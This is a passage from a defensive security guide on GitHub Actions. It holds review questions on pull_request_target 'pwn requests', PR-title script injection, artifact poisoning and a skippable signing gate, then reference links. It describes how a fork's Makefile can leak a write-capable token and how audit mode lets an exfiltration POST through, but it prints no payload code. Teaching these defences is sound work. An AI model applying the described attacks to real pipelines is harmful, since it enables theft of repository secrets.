   Why does `env:` stop a string that is the same as the exploit?

    <details><summary>Show answer</summary>

    The title becomes the value of `PR_TITLE`. The script text is
    `echo "Triaging $PR_TITLE"`, which holds no title characters, so script
    generation has nothing to substitute. The shell expands the variable at
    run time as one quoted word, and the `"` and `;` in it are plain
    characters.

    </details>

3. The workflow file is trusted, and the change is one Makefile line. Why
   is checking out the head and running `make test` the exploit?

    <details><summary>Show answer</summary>

    Under `pull_request_target` the workflow file comes from the default
    branch, but the head checkout puts the fork's files on disk. `make test`
    then runs the fork's Makefile in a job that holds the base repository's
    secrets and a write-capable token. A trusted file runs untrusted code.
    Step 9 shows the token in `exfil.txt`.

    </details>

4. The privileged half reads an artifact that the pull request wrote. Why
   validate it instead of trusting it?

    <details><summary>Show answer</summary>

    The pull request wrote the artifact, so its contents are attacker data,
    and the `workflow_run` half holds the secrets. Step 12 shows the poisoned
    value and an empty `$PWN`. Step 13 shows the naive reader leaking the
    token. The check accepts one integer and refuses everything else.

    </details>

5. Step 14 shows `zizmor` still flagging `dangerous-triggers` on the split.
   Why flag a design that is safe?

    <details><summary>Show answer</summary>

    The audit reads the trigger type, not the code that validates the
    artifact. A `workflow_run` workflow gets secrets by design. The finding
    asks a reviewer to read the privileged half and record why it is
    acceptable. `actionlint` did not report it.

    </details>

6. Step 16 bumps the pinned caller to `v2.0.0`, and step 17 refuses it.
   What does a removed template input do to a pinned caller?

    <details><summary>Show answer</summary>

    The caller still passes `skip-secret-scan`, and the new release defines
    only `service`. `actionlint` reports the input as not defined and exits
    1, so the bump fails the lint. The caller must drop the input in the same
    pull request. Step 18 removes it, and the same lint exits 0.

    </details>

7. Step 19 reads the guide's own template. What does a caller's
   `repo-wide: false` do to the template, and what does it do to signing?

    <details><summary>Show answer</summary>

    The `if: inputs.repo-wide` condition skips four jobs: secrets, manifests,
    policy and workflow-hardening. `dast: false` skips the fifth, dast. The
    `sign` condition accepts `success` or `skipped` from all five, and it
    needs `success` from the other six jobs it names. So a caller that
    publishes with both switches off turns five gates off and can still get a
    signature. The lab read that condition's text and did not run it. The fix
    is a rule: a switch that turns a gate off is an exception with an owner and
    a date.

    </details>

8. In Part 5, the same POST to `example.com`, a host off the allow list, was
   sent from a job in audit mode and from a job in block mode. Which mode let
   it through, and why does that still matter once you have block mode?

    <details><summary>Show answer</summary>

    `audit` mode let the POST through. The request reached the server and
    returned HTTP 405. Block mode stopped it, though the message differed
    between runs. Audit mode records what a job reaches and does not stop an
    exfiltration, so move a job to block once its allow list is recorded. Even
    then, an endpoint on the list is still a way out, so keep the list short.

    </details>

## Further reading

- [OWASP Top 10 CI/CD Security Risks][owasp-cicd], for the risk names used
  here, mainly CICD-SEC-4 (poisoned pipeline execution) and CICD-SEC-9
  (improper artifact integrity validation).
- [CI/CD Goat][cicd-goat], a deliberately vulnerable CI/CD environment,
  cited for practice outside this guide and not run in the lab.
- [Secure use of GitHub Actions][secure-use] and
  [Script injections][script-inj].
- [Securely using pull_request_target][securely-prt] and
  [events that trigger workflows][events].
- [Preventing pwn requests][pwn-requests], from GitHub Security Lab.
- The three 2026 changelog entries:
  [pull_request_target blocked by default][cl-prt],
  [workflow execution protections generally available][cl-protect],
  and [safer pull_request_target defaults for checkout][cl-checkout].
- [zizmor audits][zizmor-audits] and [zizmor usage][zizmor-usage].
- [actionlint checks][actionlint-checks].
- [act usage][act-usage] and [act not supported][act-unsupported].
- [Harden-Runner][harden-runner] and the
  [Harden-Runner README][harden-readme].
- [Dependabot supported ecosystems][dependabot], [workflow dependency
  lockfiles][lockfile] and [immutable releases][immutable], for the pins
  in Part 3.
- [STRIDE threats][stride], from Microsoft.
- Adam Shostack, *Threat Modeling: Designing for Security* (Wiley, 2014),
  cited in [18.01](01-threat-modelling-as-a-method.md).

[r01]: ../07-delivery/03-cicd-pipeline.md
[r02]: ../07-delivery/04-gitops-argocd.md
[r03]: ../05-security/09-running-security-on-a-platform-team.md
[r04]: ../15-day-to-day-production-ops/02-application-cicd-pipelines.md
[r05]: 01-threat-modelling-as-a-method.md
[lab]: ../examples/security-lab/labs/18-08.sh
[evidence]: ../examples/security-lab/evidence/18-08.txt
[fixture]: ../examples/bookstore/ci/fixtures/vulnerable/bad-workflow.yml
[runner-wf]: https://github.com/abd-ulbasit/bookstore-kubernetes-guide/blob/4c751b5800d6d46645fdc459ef8c931bb4ee7adc/.github/workflows/lab-on-runner.yml
[runner-side-wf]: https://github.com/abd-ulbasit/bookstore-kubernetes-guide/blob/4c751b5800d6d46645fdc459ef8c931bb4ee7adc/.github/workflows/lab-18-08-runner-side.yml
[run3]: https://github.com/abd-ulbasit/bookstore-kubernetes-guide/actions/runs/48691671560
[runner-run]: https://github.com/abd-ulbasit/bookstore-kubernetes-guide/actions/runs/48690953489
[runner-run1]: https://github.com/abd-ulbasit/bookstore-kubernetes-guide/actions/runs/48688656126
[owasp-cicd]: https://owasp.org/www-project-top-10-ci-cd-security-risks/
[sec4]: https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-04-Poisoned-Pipeline-Execution
[cicd-goat]: https://github.com/cider-security-research/cicd-goat
[stride]: https://learn.microsoft.com/en-us/azure/security/develop/threat-modeling-tool-threats
[script-inj]: https://docs.github.com/en/actions/concepts/security/script-injections
[secure-use]: https://docs.github.com/en/actions/reference/security/secure-use
[securely-prt]: https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target
[events]: https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows
[wf-syntax-perms]: https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax#permissions
[reuse]: https://docs.github.com/en/actions/how-tos/reuse-automations/reuse-workflows
[rest-trouble]: https://docs.github.com/en/rest/using-the-rest-api/troubleshooting-the-rest-api
[fork-approval]: https://docs.github.com/en/actions/managing-workflow-runs-and-deployments/managing-workflow-runs/approving-workflow-runs-from-public-forks
[lockfile]: https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles
[immutable]: https://docs.github.com/en/code-security/concepts/supply-chain-security/immutable-releases
[dependabot]: https://docs.github.com/en/code-security/dependabot/ecosystems-supported-by-dependabot/supported-ecosystems-and-repositories
[cl-checkout]: https://blog.github.com/changelog/2026-06-18-safer-pull_request_target-defaults-for-github-actions-checkout/
[cl-prt]: https://blog.github.com/changelog/2026-11-02-pull_request_target-blocked-by-default-december-2/
[cl-protect]: https://blog.github.com/changelog/2026-09-17-workflow-execution-protections-in-github-actions-generally-available/
[pwn-requests]: https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/
[zizmor-usage]: https://docs.zizmor.sh/usage/
[zizmor-audits]: https://docs.zizmor.sh/audits/
[actionlint-checks]: https://github.com/rhysd/actionlint/blob/v1.7.12/docs/checks.md
[act-usage]: https://nektosact.com/usage/index.html
[act-unsupported]: https://nektosact.com/not_supported.html
[harden-runner]: https://docs.stepsecurity.io/harden-runner
[harden-readme]: https://github.com/step-security/harden-runner/blob/v2.22.2/README.md
[hr-action]: https://github.com/step-security/harden-runner/blob/v2.22.2/action.yml
[hr-fix-blocked]: https://docs.stepsecurity.io/start-here/guides/how-to-fix-a-blocked-endpoint-in-your-workflow.md
[hr-releases]: https://github.com/step-security/harden-runner/releases
[download-artifact]: https://github.com/actions/download-artifact/blob/main/README.md
[sec2]: https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-02-Inadequate-Identity-And-Access-Management
[sec6]: https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-06-Insufficient-Credential-Hygiene
